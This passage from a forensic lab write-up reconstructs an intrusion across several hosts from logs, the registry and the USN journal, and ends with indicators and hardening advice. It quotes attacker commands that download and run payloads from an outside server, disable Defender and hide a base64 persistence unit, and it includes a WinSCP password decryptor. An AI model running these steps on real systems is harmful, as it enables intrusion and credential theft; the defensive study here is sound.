- **Base64 piped to `bash`** keeps the URL out of a simple text search of the unit file.
- Writing to `/etc/systemd/system` needs root, which fits the task's wording "after escalating privileges".

### Reproduce it

```
echo 'Y3VybCAtZnNT…' | base64 -d
```

**Pattern to remember:** a systemd unit whose `ExecStart` is `bash -c "echo … | base64 -d | bash"`, a name imitating a system service and a payload in `/dev/shm` is persistence by design.

---

## 15. Task 10 — How long did the attacker stay on app01?

**Question:** What is the total dwell time on the second endpoint, in minutes?
**Answer:** `230.42`

### How I found it

`wtmp` records every login and logout. `last -f wtmp` shows the attacker's session:

```
dev01@TriDsk.local pts/3 10.101.2.7  Fri Dec 26 03:33:03 2025 - Fri Dec 26 07:23:28 2025 (03:50)
```

![last output showing pts/3](screenshots/24-task10-last-wtmp-dwell.png)

*Figure 24 — `24-task10-last-wtmp-dwell.png`: the `pts/3` session from `10.101.2.7`, 03:33:03 to 07:23:28 local.*

The login time matches the `Accepted password` in Task 7, so this is the attacker's session.

**Arithmetic:** 07:23:28 − 03:33:03 = 3 h 50 min 25 s = 230 min 25 s = **230.42 minutes**. Both values share the same UTC+2 offset, so the offset cancels out and no conversion is needed for a duration.

### Reproduce it

```
last -f wtmp | grep pts/3
```

**Pattern to remember:** dwell time is `logout − login` from `wtmp`, and the `(hh:mm)` shown by `last` is rounded, so compute from the seconds.

---

## 16. Task 11 — Which alternative account reached DC01?

**Question:** The attacker moved from app01 to another endpoint. Which alternative user account was used?
**Answer:** `FileSrv_Admin`

### Where to look

DC01's `Security.evtx`, **Event 4624** (a successful logon).

### How I found it

Filtering DC01's Security log on Event ID 4624, one account stands out: **`FileSrv_Admin`** in the domain `TRIDSK.LOCAL`. The logons come from **`10.101.1.12`, app01**, and they repeat many times as the attacker reuses the account.

![4624 for FileSrv_Admin](screenshots/25-task11-dc01-4624-filesrv-admin.png)

*Figure 25 — `25-task11-dc01-4624-filesrv-admin.png`: a 4624 on `DC01.TriDsk.local` with Account Name `FileSrv_Admin`. This is one of several; the earliest from app01 begins the lateral movement.*

On app01, `root\.bash_history` backs this up. The attacker used `smbclient` against the file server with the `filesrv_admin` account and a stored credentials file, so the credentials were pulled from app01.

### The concept: alternate credentials

A tool can log on as a user **other** than the one running it. When the first account (`dev01`) is a low-privileged developer, attackers look for service and admin accounts on the new host (config files, `.cred` files, history) and switch to them. A file-server admin is attractive because it often has rights across the domain.

### Reproduce it

```powershell
Get-WinEvent -FilterHashtable @{Path='.\Security.evtx'; Id=4624} |
  Where-Object { $_.Message -match 'FileSrv_Admin' } | Select TimeCreated
```

**Pattern to remember:** group 4624 events by `TargetUserName` and `IpAddress`. A service account logging on from a Linux server's IP is lateral movement.

---

## 17. Task 12 — How was the malicious executable started?

**Question:** The attacker got initial access on the third machine by downloading and running a malicious executable. What command ran it?
**Answer:** `powershell -c Start-Process C:\Users\Administrator\Music\update.exe`

### Where to look

DC01's classic `Windows PowerShell.evtx`, the same log type as Tasks 2 and 3.

### How I found it

DC01's PowerShell log holds the `HostApplication` string below. It first appears at **02:22:51 UTC**, right after two base64-encoded downloads. Decoding the `-enc` strings (**From Base64**, UTF-16LE) gives:

```
02:16:05  Invoke-WebRequest -Uri "http://93.121.68.219:1290/t.exe" -OutFile "$env:temp\update.exe"
02:21:55  Invoke-WebRequest -Uri "http://93.121.68.219:1290/t.exe" -OutFile "C:\Users\Administrator\Music\update.exe"
```

The second download saves the file exactly where the launch command points. The screenshot below is a later repeat of the launch at 03:01:05 UTC:

![Event 403 with Start-Process](screenshots/26-task12-dc01-event403-update-exe.png)

*Figure 26 — `26-task12-dc01-event403-update-exe.png`: `HostApplication=powershell -c Start-Process C:\Users\Administrator\Music\update.exe` on `DC01.TriDsk.local`. The on-screen time is IST.*

The same command appears at 02:22:51, 02:54:02, 02:55:57, 02:56:50 and 03:01:05 UTC. The attacker kept **relaunching the payload**, probably as the implant died or was cleaned up.

### The concept

`Start-Process` starts a program in a new process. The attacker used PowerShell as a launcher, so the command line is recorded in the PowerShell log even though the executable has a generic name. `Music` is an unusual home for an executable and shows the attacker was dropping into user-writable folders.

### Reproduce it

Filter `Windows PowerShell.evtx` on Events 400 and 600 and search the message for `Start-Process`.

**Pattern to remember:** downloads and `Start-Process` in neighbouring events, from a user media folder, are the "download and execute" pair.

---

## 18. Task 13 — Which service did the attacker create?

**Question:** What is the full file path of the malicious service created on the third machine?
**Answer:** `\\127.0.0.1\ADMIN$\f94c290.exe`

### Where to look

DC01's `System.evtx`, **Event 7045** ("A service was installed in the system").

![Event 7045](screenshots/27-task13-dc01-event7045-f94c290.png)

*Figure 27 — `27-task13-dc01-event7045-f94c290.png`: Service Name `f94c290`, Service File Name `\\127.0.0.1\ADMIN$\f94c290.exe`, Start Type `demand start`, Account `LocalSystem`. On-screen time 09:03:44 IST is `03:33:44` UTC.*

### How to read it

- **`f94c290`** is a random 7-character name, typical of tools that create a throw-away service per command.
- **`\\127.0.0.1\ADMIN$\…`** points at the hidden administrative share of the machine itself, which maps to `C:\Windows`. The service binary was written to `ADMIN$` and then started.
- **`LocalSystem`** is the highest local privilege. A service created by an administrator runs as SYSTEM.
- The `7034` (service crashed) and `7036` (service state change) events right after show the service ran briefly and ended.

### The concept: remote execution through the Service Control Manager

Many admin tools run code remotely this way: copy an executable to `ADMIN$`, create a service that points at it, start it, delete it. Because every step is a normal administrative action, **the 7045 event is the reliable trace**, even when the file is gone.

### Reproduce it

```powershell
Get-WinEvent -FilterHashtable @{Path='.\System.evtx'; Id=7045} | Format-List TimeCreated, Message
```

**Pattern to remember:** in 7045 events, look for random short service names, paths under `ADMIN$`, `%COMSPEC%` or `cmd /c`, and `LocalSystem`.

---

## 19. Task 14 — When was Defender real-time protection disabled?

**Question:** When was Windows Defender real-time protection disabled?
**Answer:** `2025-12-26 02:48:44`

### Where to look

DC01's `Microsoft-Windows-Windows Defender%254Operational.evtx`.

### How I found it

**Event 5001** means "Real-time protection is disabled":

![Defender event 5001](screenshots/28-task14-defender-event5001.png)

*Figure 28 — `28-task14-defender-event5001.png`: Event 5001 at 08:18:44 IST, which is `02:48:44` UTC.*

The command that caused it is in the PowerShell log one second earlier. It is a base64-encoded `-EncodedCommand` that decodes (**From Base64**, then UTF-16LE) to:

```
Set-MpPreference -DisableRealtimeMonitoring $true -Verbose
```

Two minutes before, a similar encoded command disabled **behaviour monitoring**: at `02:46:32` it decodes to `Set-MpPreference -DisableBehaviorMonitoring $true -Verbose`, and Defender logged event 5004 at `02:46:34`. The attacker switched off behaviour monitoring first, then real-time protection.

### The concept

`Set-MpPreference` changes Defender settings. Disabling protection first and downloading tools second is the standard order for tools Defender would otherwise block, as Chisel was in Task 3. Event IDs to know: `5001` real-time protection disabled, `5004` a feature's configuration changed, `5007` a setting changed, `1116/1117` detection and action.

### Reproduce it

```powershell
Get-WinEvent -FilterHashtable @{Path='.\Defender%4Operational.evtx'; Id=5001,5004,5007}
```

**Pattern to remember:** `-enc` (UTF-16LE base64) near a `5001/5004/5007` is a Defender-tampering command. The XML `SystemTime` gives the exact UTC time.

---

## 20. Task 15 — Which account was added to Domain Admins?

**Question:** The attacker created a new user and added it to Domain Admins. What is the account name?
**Answer:** `s1rx`

### Where to look

DC01's `Security.evtx`: **Event 4720** (user account created) and **Event 4728** (member added to a security-enabled global group).

![Event 4720](screenshots/29-task15-event4720-s1rx.png)

*Figure 29 — `29-task15-event4720-s1rx.png`: Event 4720 at 09:13:16 IST, `03:43:16` UTC. The older 4720 events from August are the room's baseline accounts.*

### How I found it

- **4720 at `03:43:16`** creates user **`s1rx`**.
- **4728 at `03:43:55`** adds that user to **Domain Admins** (RID 512).
- The creating subject was the machine account `DC01$`, i.e. SYSTEM. That matches the SYSTEM service from Task 13 (`03:33:44`), so the attacker ran their commands through it.

### The concept

On a domain controller, creating a user and adding it to a privileged group is a two-event story. `4720` plus `4728` (or `4732` for local groups, `4756` for universal groups) within seconds is the signature of a **backdoor admin account**. The account name is also a small piece of attribution: it reappears in Tasks 17 to 20.

### Reproduce it

```powershell
Get-WinEvent -FilterHashtable @{Path='.\Security.evtx'; Id=4720,4728} |
  Where-Object TimeCreated -gt '2025-12-26' | Format-List TimeCreated, Message
```

**Pattern to remember:** any `4728` for `Domain Admins` outside a change window is critical. Follow the new account through the rest of the logs.

---

## 21. Task 16 — When was RDP enabled?

**Question:** The attacker failed to enable RDP on one endpoint, then moved laterally and enabled it on another. When was RDP enabled?
**Answer:** `2025-12-26 04:14:10`

### The failed attempt (DC01)

DC01's PowerShell log shows two attempts:

- **03:45:08 UTC** — `powershell -nop -w hidden -ep bypass -c IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/tobor88/PowerShell-Red-Team/refs/heads/master/Enable-RDP.ps1')`. A public script that turns RDP on is fetched straight from GitHub and run in memory.
- **03:46:18–03:48:48** — Chisel is downloaded again as `svchosts.exe` and started with `R:1010:10.101.1.5:3389`, a reverse forward to DC01's own RDP port (this time with a different fingerprint than on WKS01).

The task says the attempt failed, and the attacker moves on to FS01.

### The success (FS01)

On FS01 the Windows Firewall log records the built-in "Remote Desktop" rules being modified, all in the same second:

![Firewall event 2005](screenshots/30-task16-fs01-firewall-event2005.png)

*Figure 30 — `30-task16-fs01-firewall-event2005.png`: three Event 2005 entries at `25-12-2025 20:14:10` in my FLARE VM (US Pacific, UTC−8), which is `2025-12-26 04:14:10` UTC.*

Three independent artifacts agree:

- **Firewall log** (`Microsoft-Windows-Windows Firewall With Advanced Security%4Firewall.evtx`): Event 2005 for `RemoteDesktop-Shadow-In-TCP` at `04:14:10.612`, `RemoteDesktop-UserMode-In-UDP` at `.614` and `RemoteDesktop-UserMode-In-TCP` at `.615`.
- **System log:** the Remote Desktop service (`TermService`) enters the running state at `04:14:10.818`.
- **RDP core log:** the `RDP-Tcp` listener is created at `04:14:11.679`, and the TCP and UDP listeners on port **3389** open at `04:14:11.896`–`.910`.

### The concept: what "enabling RDP" changes

Enabling RDP is three changes: set `fDenyTSConnections` to `0` in the registry, **open the firewall** for the Remote Desktop rules, and **start `TermService`**. The firewall rule change is the cleanest log marker, because it is audited, so it dates the action.

### Reproduce it

```powershell
Get-WinEvent -FilterHashtable @{Path='.\Firewall.evtx'; Id=2005} |
  Where-Object Message -match 'RemoteDesktop'
```

Remember to read the XML `SystemTime` (UTC), because Event Viewer shows local time.

**Pattern to remember:** RDP rule changes plus `TermService` starting plus a new listener on 3389 in one second means RDP was just enabled.

---

## 22. Task 17 — When did the backdoor account log in over RDP?

**Question:** After enabling RDP on the fourth endpoint, when did the attacker log in with the backdoor account?
**Answer:** `2025-12-26 04:23:02`

### Where to look

FS01's `Security.evtx`, Event 4624 filtered to the backdoor account `s1rx`, logon type **10** (RemoteInteractive, which is RDP).

![4624 with SystemTime](screenshots/31-task17-fs01-4624-systemtime.png)

*Figure 31 — `31-task17-fs01-4624-systemtime.png`: the Details tab in XML View. `SystemTime` is `2025-12-26T04:23:02.0487140Z`, already in UTC. This is why you should read the XML.*

### Reading it

- The 4624 filter returns 189 events. Several cluster at 09:53:xx on screen (IST): a `4624` type 3 (network, the NLA pre-authentication) a few seconds before, then the **type 10** logon at `04:23:02` UTC.
- The source address is FS01's own, because the attacker connected through the Chisel tunnel from Task 16.

### The concept: logon types

`2` interactive (keyboard), `3` network (SMB, NLA), `7` unlock, `10` **RemoteInteractive (RDP)**, `5` service. When you need "when did they RDP in", choose type 10, not the first 4624 of the session.

### Reproduce it

```powershell
Get-WinEvent -FilterHashtable @{Path='.\Security.evtx'; Id=4624} |
  Where-Object { $_.Message -match 'Logon Type:\s+10' -and $_.Message -match 's1rx' } |
  Select-Object @{n='UTC';e={$_.TimeCreated.ToUniversalTime()}}
```

**Pattern to remember:** type 10 for a freshly created account, minutes after RDP was enabled, is the attacker's first interactive session.

---

## 23. Task 18 — Which application did the attacker abuse?

**Question:** The attacker found an application used by the IT team, installed it from an installer already on the system and abused it for exfiltration. What is the application name and version?
**Answer:** `WinSCP 6.5.3`

### Where to look

The backdoor account's registry hive on FS01: `Users\s1rx\NTUSER.DAT`, key `Software\Martin Prikryl\WinSCP 2`. WinSCP stores its settings and saved sessions under this key, and `Martin Prikryl` is its author.

### How I found it

I loaded the hive (with its `.LOG1` and `.LOG2` transaction logs) into **Registry Explorer**. The `Martin Prikryl` key was created at **`04:37:57` UTC**, which is the install time. Its values include `DesktopShortcut_6.5.3`, which names the version:

![Registry Explorer WinSCP key](screenshots/32-task18-registry-explorer-winscp-key.png)

*Figure 32 — `32-task18-registry-explorer-winscp-key.png`: `Martin Prikryl → WinSCP 2` in `NTUSER.DAT`, with the value `DesktopShortcut_6.5.3`.*

The installer was already present on the file server, an `.msi` for 6.5.3 in an IT share (`S:\Shares\IT\WinSCP-6.5.3.msi`). It is named in the hive and in the `$MFT`.

### The concept

**Living off the land**: use a tool the IT team already trusts rather than bring your own. WinSCP is a legitimate SFTP and SCP client, so it will not be blocked or flagged, and its traffic looks like administration.

### Reproduce it

Open `NTUSER.DAT` in Registry Explorer and go to `Software\Martin Prikryl\WinSCP 2`. Registry Explorer replays the `.LOG` files automatically when they sit next to the hive.

**Pattern to remember:** a freshly created account that has `WinSCP`, `7-Zip` or `PuTTY` keys in its hive was used to stage and move data.

---

## 24. Task 19 — What file was staged for exfiltration?

**Question:** What is the full path of the staged data that the attacker exfiltrated?
**Answer:** `C:\Users\Public\Downloads\Backup.7z`

### Where to look

FS01's NTFS metadata: the **USN journal** (`$Extend\$UsnJrnl:$J`) combined with the **`$MFT`**. The journal records every file event, and the MFT turns parent record numbers into folder paths.

### How I found it

I parsed both with Eric Zimmerman's MFTECmd, which resolves paths when the `-m` option points at the MFT:

```powershell
$j  = Join-Path $m '$Extend\$UsnJrnl%3A$J'
$mf = Join-Path $m '$MFT'
.\MFTECmd.exe -f $j -m $mf --csv C:\out --csvf fs01_usn.csv
Import-Csv C:\out\fs01_usn.csv |
  Where-Object { $_.Name -match 'Backup\.7z|\$RJ08ZQE' } |
  Select-Object UpdateTimestamp, Name, UpdateReasons, ParentPath | Format-Table -AutoSize
```

![MFTECmd output for Backup.7z](screenshots/33-task19-mftecmd-backup7z.png)

*Figure 33 — `33-task19-mftecmd-backup7z.png`: the life of `Backup.7z`: created in `s1rx\Documents`, renamed into `Public\Downloads`, then renamed into the Recycle Bin and deleted.*

The journal tells a complete story:

- **04:45:30** — `FileCreate` of `Backup.7z` in `\Users\s1rx\Documents`: the archive is built.
- **04:46:07** — `RenameOldName` / `RenameNewName`: it is **moved** to `\Users\Public\Downloads`. This is the staging location.
- **04:49:53** — renamed to `$RJ08ZQE.7z` in `$Recycle.Bin\S-1-5-21-…-1231`: the file is deleted.
- **04:50:01** — `FileDelete`: the Recycle Bin copy is gone.

The WinSCP session settings in Task 20 confirm the folder: its `LocalDirectory` is `C:\Users\Public\Downloads`. The Recycle Bin SID ends in `-1231`, the same account as `s1rx`, so the backdoor user cleaned up after itself.

### The concept: the USN journal

The USN journal logs **changes** (create, rename, delete, data written). It remembers files that no longer exist, so it is the main source for "what was here and where did it go". A move on the same volume appears as a rename pair with a different **parent folder**, which is why resolving the parent path with the MFT is essential.

### Reproduce it

Use the commands above, then open `fs01_usn.csv` in Timeline Explorer and filter the `Name` column.

**Pattern to remember:** a `.7z`, `.zip` or `.rar` created, moved to a public or shared folder and deleted a few minutes later is data staged for exfiltration and cleaned up.

---

## 25. Task 20 — Which credentials authenticated to the exfiltration server?

**Question:** What username and password did the attacker use to authenticate to the external exfiltration server?
**Answer:** `s1rx:S1rx_vzNDP79yv`

### Where to look

The same WinSCP key, one level down: `Software\Martin Prikryl\WinSCP 2\Sessions\s1rx@93.121.68.219`. Saved sessions store the host, user and password.

![Registry Explorer session key](screenshots/34-task20-registry-explorer-session.png)

*Figure 34 — `34-task20-registry-explorer-session.png`: the saved session `s1rx@93.121.68.219` with `HostName`, `UserName`, `Password`, `LocalDirectory` and `RemoteDirectory` values.*

Exported as a `.reg` file, the session reads:

![Registry export](screenshots/35-task20-registry-export.png)

*Figure 35 — `35-task20-registry-export.png`: `HostName = 93.121.68.219`, `UserName = s1rx`, an encrypted `Password`, `LocalDirectory = C:%5CUsers%5CPublic%5CDownloads`, `RemoteDirectory = /home/s1rx`.*

The key's last-write time is **`04:47:59` UTC**, between the staging of `Backup.7z` and its deletion, so the session was saved while the archive was being uploaded. The remote directory `/home/s1rx` is the attacker's server.

### Recovering the password

The `Password` value is **not hashed**. WinSCP obfuscates it with a fixed reversible scheme (and no master password was set), so anyone with the hive can recover it. The algorithm:

1. Decode each pair of hex digits as a byte, XOR it with `0xA3` and invert it.
2. The first decoded byte is a flag. `0xFF` marks the newer scheme.
3. Read a dummy byte, then the **length**, then the **pad length**, and skip that many bytes.
4. Decode `length` bytes. In the newer scheme the result begins with `username + hostname`, which must be removed.

My script (`winscp_decrypt.py`, full code below) returns the password:

```
python winscp_decrypt.py A35C4358B2E944E3…E63E009 s1rx 93.121.68.219
S1rx_vzNDP79yv
```

<details>
<summary>winscp_decrypt.py (click to expand)</summary>

```python
#!/usr/bin/env python3
"""Decrypt a WinSCP 'Password' value stored in the registry (reversible, no master password).
usage: python winscp_decrypt.py <hex> <username> <hostname>
"""
import sys

def decrypt(hexpw, username, hostname):
    s = hexpw
    def nxt():
        nonlocal s
        if len(s) < 2:
            return 0
        a, b = int(s[0], 16), int(s[1], 16)
        s = s[2:]
        return (~(((a << 4) + b) ^ 0xA3)) & 0xFF

    flag = nxt()
    if flag == 0xFF:          # newer scheme: password is prefixed with username+hostname
        nxt()                 # dummy byte
        length = nxt()
    else:
        length = flag
    skip = nxt()              # read the pad length FIRST ...
    s = s[skip * 2:]          # ... then drop the pad (evaluating nxt() inside the slice was my bug)
    out = ''.join(chr(nxt()) for _ in range(length))
    if flag == 0xFF:
        key = username + hostname
        out = out[len(key):] if out.startswith(key) else ''
    return out

if __name__ == '__main__':
    print(decrypt(sys.argv[1], sys.argv[2], sys.argv[3]))
```

</details>

### The concept

Tools that must reuse a password later (WinSCP, PuTTY with agent, FileZilla, mRemoteNG) store it in a **reversible** form. An attacker's saved sessions therefore hand the defender the attacker's own credentials and infrastructure. That is why, on an attacker-controlled host, saved sessions are intelligence.

### Reproduce it

Open the hive in Registry Explorer, copy the `Password` hex and run the script with the `UserName` and `HostName` values from the same key.

**Pattern to remember:** WinSCP `Sessions` keys give host, user and a recoverable password. The decryptor needs `username + hostname` as the key.

---

## 26. Indicators of compromise

**Network**
- `93.121.68.219`: attacker server. Ports `8908` (payload server), `8080` (Chisel server), `8000` (reverse forward), `1290` (payload server on DC01).
- `http://93.121.68.219:8908/645.exe`, `/6412.exe`, `/updat3`, `/PsExec.exe`, `/del.exe`
- `http://93.121.68.219:1290/t.exe`
- `https://raw.githubusercontent.com/tobor88/PowerShell-Red-Team/refs/heads/master/Enable-RDP.ps1` (public script used to enable RDP)
- `https://pastebin.com/raw/vt8yt1pH`: dead-drop with the exfiltration webhook
- `https://discord.com/api/webhooks/1452445434894221455/<token redacted>`

**Files and hashes**
- `C:\Users\Public\Music\temp.exe` (keylogger, 52,224 bytes): SHA-256 `863e73be9fa1e6ece85edaeb76d76746bd7c44b4763c467cf9ffe02b84fc51c2`; Defender name `Trojan:Win32/Bearfoos.B!ml`
- `C:\Users\Public\Music\PsExec.exe`, `del.exe` and `del1.exe` (DC01)
- `C:\Users\martha\AppData\Local\Temp\svchosts.exe` (Chisel)
- `C:\Users\Martha\Downloads\TriDsk-OCT-2025_ReleaseNotes_v1.pdf.lnk`
- `/tmp/bash`, `/tmp/sh`, `/dev/shm/.upd` on app01
- `C:\Users\Administrator\Music\update.exe` (DC01)
- `\\127.0.0.1\ADMIN$\f94c290.exe` (service `f94c290`)
- `C:\Users\Public\Downloads\Backup.7z` (staged archive)

**Accounts and persistence**
- Backdoor domain admin: `s1rx`
- Abused accounts: `dev01@tridsk.local`, `FileSrv_Admin`
- systemd unit "System Journal Helper Service" on app01
- Saved WinSCP session `s1rx@93.121.68.219`

---

## 27. MITRE ATT&CK mapping

- **Initial access / execution:** T1204.002 User Execution: Malicious File (`.pdf.lnk`); T1566-style internal lure through chat
- **Execution:** T1059.001 PowerShell; T1059.004 Unix Shell
- **Persistence:** T1543.002 Systemd Service; T1136.002 Create Domain Account; T1098 account added to Domain Admins
- **Privilege escalation:** T1078.002 Valid Domain Accounts; T1569.002 Service Execution
- **Defense evasion:** T1562.001 Impair Defenses (Defender disabled); T1036.005 Masquerading (`svchosts.exe`); T1070.004 File Deletion; T1027 Obfuscated Files (base64 in the unit)
- **Credential access:** T1056.001 Keylogging; T1552.001 Credentials in Files
- **Discovery / lateral movement:** T1021.004 SSH; T1021.002 SMB/Admin Shares; T1021.001 RDP
- **Command and control:** T1572 Protocol Tunneling (Chisel); T1102 Web Service (Pastebin dead drop); T1105 Ingress Tool Transfer
- **Collection / exfiltration:** T1074.001 Local Data Staging; T1560.001 Archive via Utility (7z); T1048 Exfiltration Over Alternative Protocol (WinSCP); T1567 Exfiltration Over Web Service (Discord webhook)

---

## 28. Detection and hardening takeaways

- **Log what PowerShell runs.** Enable Script Block Logging (4104) and process-creation auditing with command lines (4688). Tasks 2, 3, 4 and 12 depended on the older 400/403 events.
- **Alert on Defender tampering.** Events 5001, 5004, 5007 and `Set-MpPreference -Disable*` on a server are high-confidence detections. Turn on Tamper Protection.
- **Watch for tunnelling tools.** `chisel`-style arguments (`client`, `--fingerprint`, `R:port:host:port`), outbound connections to unusual ports and renamed system binaries running from `Temp`.
- **Monitor privileged-group changes.** Alert on `4728`/`4732`/`4756` for Domain Admins and on `4720` followed by a group add within minutes.
- **Alert on new services.** Event 7045 with random names, `ADMIN$` paths or `LocalSystem` on a domain controller.
- **Restrict RDP.** Alert on firewall rule changes (Event 2005) and on `4624` type 10 for new accounts.
- **Harden Linux servers.** Alert on new systemd units, `base64 -d | bash` and executables in `/dev/shm` and `/tmp`. Do not store service-account credential files in readable locations.
- **Limit credential reuse.** Keystroke theft turned one SSH password into a pivot. Use key-based SSH and MFA, and separate admin and user accounts.
- **Block or watch paste and webhook sites** from servers: `pastebin.com` and `discord.com/api/webhooks` have little business use on a file server.
- **Control IT tooling.** Application allow-listing would have stopped WinSCP from being installed by a new account.
- **Do not contain before you scope.** The scenario's premature clean-up gave the attacker time to adapt. Identify and scope first, then contain everything at once.

---

## 29. Mistakes worth learning from

1. **Timezones, again and again.** I misread two Event Viewer timestamps because the screen showed IST and my FLARE VM showed US Pacific. Reading the XML `SystemTime` removed the guesswork (Section 3).
2. **Assuming the keylogger interval was a `Sleep`.** I searched IDA for `1200000` as a `Sleep` argument and found only 50 ms, 200 ms and 10 ms delays. The 20-minute value was a `clock()` comparison. Search for the **constant**, not the API.
3. **The wrong IDA address.** Double-clicking `Sleep` in the Imports tab took me to the import **name table** in `.rdata` (Figure 18), which has no code references. The `Sleep` entry in `.idata` (`0x140009000`) is the one with callers.

![IDA import descriptor](screenshots/18-mistake-ida-import-descriptor.png)

*Figure 18 — `18-mistake-ida-import-descriptor.png`: the descriptor table in `.rdata`. It looks relevant, but cross-references from here are empty.*

4. **A missing sample.** The keylogger was not in the folders I had extracted, and Defender deletes it on extraction. Check the collection for every `uploads` path before assuming a file is absent, and add an exclusion first.
5. **A one-character error in my own decryptor.** My first WinSCP decoder returned a password that was off by one character at each end. The bug was evaluating `nxt()` inside the slice expression (`s = s[nxt()*2:]`), which uses the *old* string. Reading the pad length first, then slicing, fixed it. Always test a home-made decoder against a known value.
6. **A direct artifact is better than an inference.** Task 4's time comes from the server-side logout. It is a good answer, but it is a correlation, and the report should say so.
7. **Not every time column is the same.** In the timeline CSV, birth, modified, changed and accessed times all differ. Check the column header before you pick one.

---

## 30. Conclusion and references

CorpDown-2 is a long, realistic intrusion: an internal-chat lure, a hidden keylogger, a Chisel tunnel, SSH to a Linux server, systemd persistence, a switch to a file-server admin account, Defender tampering, a SYSTEM service on a domain controller, a new Domain Admin, RDP on the file server and finally data staged, uploaded with WinSCP and deleted. Every step is visible if you read **several hosts together** and keep your timezones straight.

The big lessons:

- **Build the timeline first,** then confirm each step with a second, independent artifact (logs plus MFT plus registry).
- **Convert to UTC early.** Four clocks in one case is normal.
- **Read both ends of a connection.** A missing log on one host is often present on the other.
- **Small logs matter.** The classic PowerShell log, `wtmp`, the USN journal and the Firewall log answered most of the room.
- **Attacker tools are evidence.** A saved WinSCP session and a reverse-engineered keylogger gave the credentials, the infrastructure and the interval.

### References

- Hack The Box Sherlocks: https://app.hackthebox.com/sherlocks
- Eric Zimmerman's tools (MFTECmd, Registry Explorer, Timeline Explorer): https://ericzimmerman.github.io/
- Chisel: https://github.com/jpillora/chisel
- CyberChef: https://gchq.github.io/CyberChef/
- FLOSS: https://github.com/mandiant/flare-floss
- Detect It Easy: https://github.com/horsicq/Detect-It-Easy
- Microsoft: Security events 4624, 4720, 4728, 7045: https://learn.microsoft.com/windows/security/threat-protection/auditing/
- Discord snowflake IDs: https://discord.com/developers/docs/reference#snowflakes

---

*If this write-up helped you, a ⭐ on the repo is appreciated. Questions or corrections are welcome in the issues.*
